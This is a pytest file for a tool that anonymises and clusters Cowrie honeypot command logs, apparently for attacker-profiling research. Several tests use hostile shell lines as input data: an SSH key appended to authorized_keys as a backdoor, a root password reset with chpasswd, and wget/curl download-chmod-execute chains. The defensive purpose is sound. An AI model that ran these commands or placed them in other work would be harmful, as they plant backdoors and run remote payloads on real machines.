import gzip, json, zipfile
import profile_dataset as p

K = "ssh-rsa " + "AAAA" + "B" * 60
K2 = "ssh-rsa " + "AAAA" + "C" * 60


def test_key_and_its_comment_are_hidden():
    t = p.template(f'echo "{K} mdrfckr">>.ssh/authorized_keys')
    assert "mdrfckr" not in t and "AAAA" not in t and "<key>" in t


def test_url_ip_and_password_are_hidden():
    t = p.template('wget http://1.2.3.4/x.sh; echo "root:Secret99"|chpasswd')
    assert "1.2.3" not in t and "x.sh" not in t and "Secret" not in t


def test_two_urls_on_one_host_are_one_artefact():
    assert p.artefacts("wget http://1.2.3.4/a; curl http://1.2.3.4/b") == {("host", "1.2.3.4")}


def test_private_and_common_hosts_ignored():
    assert not p.artefacts("ping 10.0.0.1; ping 8.8.8.8; curl https://raw.githubusercontent.com/a/b; curl http://localhost/x")


def test_usable_needs_two_ips_and_two_templates():
    c = p.Counter()
    c.add("a", [f"echo {K}"]); c.add("b", [f"echo {K}"])
    assert c.usable()["two_ips"] == 1 and c.usable()["usable"] == 0
    c.add("b", [f"id; echo {K}"])
    assert c.usable()["usable"] == 1


def test_cooccurring_artefacts_count_once():
    c = p.Counter()
    c.add("a", [f"echo {K}", "wget http://1.2.3.4/a"])
    c.add("b", [f"echo {K}"]); c.add("d", ["wget http://1.2.3.4/a", "id"])
    assert c.usable()["all"] == 1


def test_shared_ip_and_template_merge_only_in_stricter_counts():
    c = p.Counter()
    c.add("a", [f"echo '{K}'"]); c.add("b", [f"id; echo '{K}'"])
    c.add("x", [f"echo '{K2}'"]); c.add("y", [f"ls; echo '{K2}'"])
    assert c.usable()["usable"] == 2 and c.usable(True)["usable"] == 2
    assert c.usable(True, True)["usable"] == 1


def test_cowrie_zip_reader_and_bad_rows(tmp_path):
    ev = [dict(eventid="cowrie.command.input", session="s1", src_ip="aaaaaaaa", honeypot_ip="h", input="id", ts="2025-07-01"),
          dict(eventid="cowrie.session.file_download", session="s1", src_ip="aaaaaaaa", honeypot_ip="h", shasum="a" * 64),
          dict(eventid="cowrie.command.input", session="s1", src_ip="bbbbbbbb", honeypot_ip="h2", input="ls")]
    body = "\n".join(map(json.dumps, ev)) + "\n{broken\n[]\n"
    z = tmp_path / "data_all.zip"
    with zipfile.ZipFile(z, "w") as f:
        f.writestr("d/1.json.gz", gzip.compress(body.encode()))
    c = p.Counter(); p.cowrie(str(z), c)
    r = c.report()
    assert (r["events"], r["bad_rows"], r["command_groups"], r["groups_with_artefact"]) == (3, 2, 2, 1)


def test_report_never_prints_raw_values():
    c = p.Counter(); c.add("203.0.113.9", ["wget http://1.2.3.4/a", f"echo {K}"])
    s = json.dumps(c.report())
    assert "1.2.3.4" not in s and "203.0.113.9" not in s and "AAAA" not in s


def test_random_drop_names_do_not_create_templates():
    f = 'curl http://1.2.3.4/linux -o /tmp/{0}; chmod +x /tmp/{0}; /tmp/{0}'
    assert p.template(f.format("Miy0IXeYxk")) == p.template(f.format("qPzLwErTy"))


def test_skeleton_ignores_arguments():
    assert p.skeleton("wget http://1.2.3.4/a; chmod 777 a; ./a") == p.skeleton("wget http://1.2.3.5/b; chmod +x b; ./b")
    assert p.skeleton("uname -a") != p.skeleton("id")


def test_strict_count_needs_different_programs():
    c = p.Counter()
    c.add("a", [f"echo '{K}' x"]); c.add("b", [f"echo '{K}' y z"])
    assert c.usable()["usable"] == 1 and c.usable(strict=True)["usable"] == 0


def test_absorbed_counts_loose_groups_inside_the_largest_merged_group():
    c = p.Counter()
    # Two loose groups joined by a shared IP, a third that shares nothing.
    c.add("a", [f"echo '{K}'"]); c.add("b", [f"id; echo '{K}'"])
    c.add("b", [f"ls; echo '{K2}'"]); c.add("d", [f"pwd; echo '{K2}'"])
    c.add("x", ["wget http://1.2.3.4/a"]); c.add("y", ["w; wget http://1.2.3.4/a"])
    assert c.absorbed(True, True) == {"loose_usable": 3, "in_largest": 2, "in_fullest": 2}
    assert c.absorbed(False, True) == {"loose_usable": 3, "in_largest": 1, "in_fullest": 1}


def test_report_includes_safeguard_for_each_merge_cause():
    c = p.Counter()
    c.add("a", [f"echo '{K}'"]); c.add("b", [f"id; echo '{K}'"])
    r = c.report()
    one = {"loose_usable": 1, "in_largest": 1, "in_fullest": 1}
    assert (r["absorbed_C"], r["absorbed_ip_only"], r["absorbed_template_only"]) == (one, one, one)
